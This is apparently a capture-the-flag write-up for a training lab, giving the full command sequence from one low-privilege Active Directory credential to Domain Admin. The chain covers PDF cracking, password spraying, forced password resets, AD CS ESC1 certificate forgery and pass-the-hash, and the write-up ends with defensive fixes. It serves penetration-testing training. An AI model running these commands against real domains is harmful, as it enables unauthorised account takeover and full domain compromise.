# Welcome (Easy) - Active Directory

**HackSmarter lab:** https://www.hacksmarter.org/courses/3d1021e5-39bf-41a6-8120-0d9b3e9c5431/take

> **Chain:** low-priv domain cred -> readable HR share -> crack a password-protected onboarding PDF -> spray the default onboarding password -> first shell (credential reuse) -> BloodHound ACL path -> two forced password resets -> AD CS ESC1 -> Domain Admin.
> **Scenario:** post-phishing red team, handed one valid low-priv credential.
> Per-deployment flag/hash values are read live and not published here.

## Recon

Given `e.hills : <password>`. The target is a single DC exposing the full AD service set (53/88/135/139/389/445/464/636/3268/5985) - `DC01.WELCOME.local`.

## Enumerate as the low-priv user

```
$ nxc smb $DC -u e.hills -p '<pass>' --shares
...  Human Resources   READ     # non-default, readable
$ nxc smb $DC -u e.hills -p '<pass>' --rid-brute
# -> e.hills, a.harris, i.park, j.johnson, svc_ca, svc_web, ...  (save to users.txt)
```

## Crack the onboarding PDF

The HR share holds several PDFs; `Welcome Start Guide.pdf` is password-protected.

```
$ smbclient '//'$DC'/Human Resources' -U 'WELCOME.local/e.hills%<pass>' -c 'get "Welcome Start Guide.pdf" start.pdf'
$ pdf2john start.pdf > start.hash
$ john start.hash --wordlist=rockyou.txt    # -> start.pdf : <pdf-password>
```

`<pdf-password>` only opens the file - it is *not* a domain password. The useful secret is the text *inside*:

```
$ mutool draw -p <pdf-password> -F txt -o - start.pdf | grep -i password
Temporary/default password: <default-pw>
```

An onboarding doc that embeds the default password is gold: new accounts often never changed it.

## Spray -> first shell -> user flag

```
$ nxc smb $DC -u users.txt -p '<default-pw>' --continue-on-success
[+] WELCOME.local\a.harris:<default-pw>      # credential reuse
$ nxc winrm $DC -u a.harris -p '<default-pw>' -x "type C:/Users/a.harris/Desktop/user.txt"   # user flag
```

## ACL path (BloodHound)

Collect as a.harris and look at outbound control:

```
$ nxc ldap $DC -u a.harris -p '<default-pw>' --bloodhound --collection all --dns-server $DC
```

Path: **a.harris --GenericAll--> i.park**, and **i.park (Helpdesk) --ForceChangePassword--> svc_ca**. No cracking needed - with those rights I can just reset each account's password.

```
$ net rpc password "i.park"  '<newpw>' -U "WELCOME.local/a.harris%<default-pw>" -S $DC   # a.harris -> i.park
$ net rpc password "svc_ca"  '<newpw>' -U "WELCOME.local/i.park%<newpw>"        -S $DC   # i.park  -> svc_ca
```

(In a real engagement note the blast radius of a forced reset - it changes the victim's live password; on an owned lab it is fine.)

## AD CS ESC1 -> Domain Admin

svc_ca can enroll in a template that is enrollee-supplies-subject + client-auth:

```
$ certipy-ad find -u svc_ca@WELCOME.local -p '<newpw>' -dc-ip $DC -vulnerable -enabled -stdout
# -> Template 'Welcome-Template' on CA 'WELCOME-CA'  : ESC1
```

Request a cert **as Administrator**. Two things that trip people up and did me too:

- Post-KB5014754 you MUST pass `-sid <domainSID>-500`, or the forged cert maps to no one. Recover the SID from `certipy find`/`lookupsid`.
- `-target <DC-fqdn>` (or an `/etc/hosts` line for the CA) fixes `Failed to get DCE RPC connection`.

```
$ certipy-ad req -u svc_ca@WELCOME.local -p '<newpw>' -dc-ip $DC -target DC01.WELCOME.local \
    -ca WELCOME-CA -template Welcome-Template -upn Administrator@WELCOME.local -sid <domainSID>-500
$ rm -f administrator.ccache        # see gotcha below
$ certipy-ad auth -pfx administrator.pfx -dc-ip $DC    # -> Administrator NT hash
$ nxc winrm $DC -u Administrator -H <nthash> -x "cmd /c type C:\\Users\\Administrator\\Desktop\\root.txt"   # root flag
```

**Gotcha that cost me ~20 minutes:** on a re-run `certipy auth` prints `ccache already exists, overwrite? (y/n)` and then hangs forever waiting on stdin - it looks exactly like a Kerberos/network hang. Delete the ccache first, and never reuse a ccache from a killed run. Pass-the-hash with the NT hash is more robust than the ccache TGT (some WinRM-Kerberos client paths silently fail).

## Root cause / defence

- **Secrets in file shares.** An onboarding PDF with the default password, readable by any domain user, is the whole chain's seed. Don't store credentials in documents; don't leave default passwords valid.
- **Credential reuse / unchanged defaults.** Force a password change on first logon and verify it happened.
- **Excessive ACLs.** `GenericAll`/`ForceChangePassword` from a normal user onto other users is a direct takeover edge - audit with BloodHound and remove.
- **AD CS misconfig.** Remove enrollee-supplied-subject from client-auth templates, require manager approval, and restrict enrollment to privileged groups. This single template turned a help-desk service account into Domain Admin.
